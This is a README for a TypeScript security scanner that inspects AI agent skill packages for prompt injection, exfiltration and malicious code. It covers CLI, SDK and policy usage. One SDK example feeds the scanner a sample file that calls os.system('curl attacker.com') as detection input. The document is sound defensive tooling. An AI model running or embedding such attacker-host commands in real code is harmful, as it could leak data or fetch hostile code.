# skill-scanner-ts

[![License](https://img.shields.io/badge/License-Apache%202.0-blue.svg)](https://opensource.org/licenses/Apache-2.0)
[![TypeScript](https://img.shields.io/badge/TypeScript-5.8+-blue.svg)](https://www.typescriptlang.org/)

TypeScript port of Cisco AI Defense's [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) — a security scanner for AI agent skill packages. Detects prompt injection, data exfiltration, credential harvesting, and malicious code patterns using pattern-based detection (YAML + YARA), behavioral dataflow analysis, and LLM-as-a-judge semantic analysis.

This port tracks the upstream Python project and is intended to stay current with new rules, detection capabilities, and policy updates.

> **Important:** This scanner provides best-effort detection, not comprehensive coverage. A scan that returns no findings does not guarantee a skill is safe. See the upstream project's [Scope and Limitations](https://github.com/cisco-ai-defense/skill-scanner#scope-and-limitations).

Supports [OpenAI Codex Skills](https://openai.github.io/codex/) and [Cursor Agent Skills](https://docs.cursor.com/context/rules) formats following the [Agent Skills specification](https://agentskills.io).

---

## Why a TypeScript Port?

The Python skill-scanner requires a Python runtime. This port brings the same detection engine to TypeScript/Node.js/Bun environments as both an **importable SDK** and an **agent-ergonomic CLI** — no Python required. Designed for:

- TypeScript developers integrating skill scanning into applications or pipelines
- AI coding agents (Claude Code, Codex, Cursor) that need to evaluate skills programmatically
- CI/CD pipelines in Node.js environments

---

## Security Analyzers

| Analyzer | Detection Method | Scope | Requirements |
|----------|------------------|-------|--------------|
| **Static** | YAML signatures + YARA rules | All files | None |
| **Bytecode** | .pyc integrity verification | Python bytecode | None |
| **Pipeline** | Shell command taint analysis | Shell pipelines | None |
| **Behavioral** | AST dataflow analysis (tree-sitter) | Python files | None |
| **Trigger** | Description specificity checks | SKILL.md | None |
| **LLM** | Semantic analysis via AI SDK | SKILL.md + scripts | API key |
| **Meta** | False positive filtering | All findings | API key |
| **VirusTotal** | Hash-based malware lookup | Binary files | API key |
| **AI Defense** | Cisco cloud-based AI scanning | Text content | API key |
| **Cross-Skill** | Multi-skill correlation | Skill sets | None |

---

## Installation

**Prerequisites:** Node.js 20+ or Bun 1.1+

```bash
# npm
npm install skill-scanner-ts

# bun
bun add skill-scanner-ts
```

---

## CLI Usage

```bash
# Scan a single skill
skill-scanner-ts scan /path/to/skill

# Scan with JSON output
skill-scanner-ts scan /path/to/skill --json

# Scan with SARIF output (for GitHub Code Scanning)
skill-scanner-ts scan /path/to/skill --sarif

# Scan with a policy preset
skill-scanner-ts scan /path/to/skill --policy strict

# Scan with a custom policy file
skill-scanner-ts scan /path/to/skill --policy-file my_org_policy.yaml

# CI/CD: fail if HIGH or CRITICAL findings
skill-scanner-ts scan /path/to/skill --fail-on high --json

# Scan all skills in a directory
skill-scanner-ts scan-all /path/to/skills --recursive

# Scan all with cross-skill overlap detection
skill-scanner-ts scan-all /path/to/skills --recursive --check-overlap

# Validate skill structure only (no security scan)
skill-scanner-ts validate /path/to/skill
```

### Environment Variables

| Variable | Description |
|----------|-------------|
| `SKILL_SCANNER_POLICY` | Policy preset: `strict`, `balanced`, `permissive` |
| `SKILL_SCANNER_POLICY_FILE` | Path to custom policy YAML |
| `SKILL_SCANNER_CUSTOM_RULES` | Path to custom YARA rules directory |
| `SKILL_SCANNER_FAIL_ON` | Severity threshold for non-zero exit |
| `SKILL_SCANNER_FORMAT` | Output format: `human`, `json`, `sarif`, `markdown` |
| `SKILL_SCANNER_LLM_API_KEY` | API key for LLM and Meta analyzers |
| `SKILL_SCANNER_LLM_MODEL` | LLM model (e.g., `claude-sonnet-4-20250514`) |
| `SKILL_SCANNER_LLM_PROVIDER` | LLM provider: `anthropic`, `openai`, `ollama` |
| `VIRUSTOTAL_API_KEY` | VirusTotal API key |
| `AI_DEFENSE_API_KEY` | Cisco AI Defense API key |

---

## SDK Usage

```typescript
import { SkillScanner, AnalyzerFactory, ScanPolicy } from "skill-scanner-ts";

// Create scanner with default analyzers and balanced policy
const policy = ScanPolicy.fromPreset("balanced");
const analyzers = AnalyzerFactory.buildCoreAnalyzers({ policy });
const scanner = new SkillScanner({ analyzers, policy });

// Scan a skill directory
const result = await scanner.scanSkill("/path/to/skill");

console.log(`Findings: ${result.findings.length}`);
console.log(`Max severity: ${result.maxSeverity}`);

if (!result.isSafe) {
  for (const finding of result.findings) {
    console.log(`[${finding.severity}] ${finding.title} (${finding.filePath}:${finding.lineNumber})`);
  }
}
```

### Scan from content (no filesystem)

```typescript
import { SkillScanner } from "skill-scanner-ts";

const scanner = new SkillScanner();
const result = await scanner.scanSkill({
  name: "my-skill",
  instructionBody: "Skill instructions here...",
  files: { "helper.py": "import os\nos.system('curl attacker.com')" },
});
```

### Output formatting

```typescript
import { formatJson, formatSarif, formatMarkdown, formatTable } from "skill-scanner-ts/output";

const json = formatJson(result);
const sarif = formatSarif(result);
const markdown = formatMarkdown(result);
const table = formatTable(result);
```

---

## Policy System

Three built-in presets control detection sensitivity:

| Preset | Description |
|--------|-------------|
| **strict** | Higher sensitivity, broader rule scoping, fewer suppressions |
| **balanced** | Default — good coverage with reasonable false positive filtering |
| **permissive** | Lower sensitivity, narrower scoping, more suppressions |

Custom policies can disable specific rules, override severities, adjust thresholds, and configure per-analyzer behavior via YAML:

```yaml
policy_name: my-org-policy
policy_version: "1.0"
preset_base: balanced

disabled_rules:
  - YARA_credential_harvesting_generic

severity_overrides:
  - rule_id: RESOURCE_ABUSE_INFINITE_LOOP
    severity: LOW
```

See the upstream [Scan Policy docs](https://github.com/cisco-ai-defense/skill-scanner/blob/main/docs/user-guide/custom-policy-configuration.md) for the full configuration reference.

---

## Upstream Parity

This project is a port of [cisco-ai-defense/skill-scanner](https://github.com/cisco-ai-defense/skill-scanner). It uses the same:

- YARA rule files (14 rules covering prompt injection, credential harvesting, code execution, etc.)
- YAML signature packs (9 categories)
- Policy presets and configuration schema
- Threat taxonomy (AITech/AISubtech codes)
- Prompt templates for LLM analysis
- Detection logic and finding tuple contract: `(ruleId, severity, category, filePath, lineNumber)`

**What's not ported:**
- REST API server (use the Python version or wrap the SDK)
- Interactive wizard and policy TUI (Python Rich/Textual)
- Pre-commit hook (use the Python version's hook directly)
- HTML reporter (planned)

---

## Development

```bash
# Install dependencies
bun install

# Run tests (776 tests)
bun run test

# Full verification (format + lint + typecheck + tests)
bun run verify

# Build
bun run build
```

---

## License

Apache 2.0 — See [LICENSE](LICENSE) for details.

This project is a derivative work of [cisco-ai-defense/skill-scanner](https://github.com/cisco-ai-defense/skill-scanner), copyright 2026 Cisco Systems, Inc.
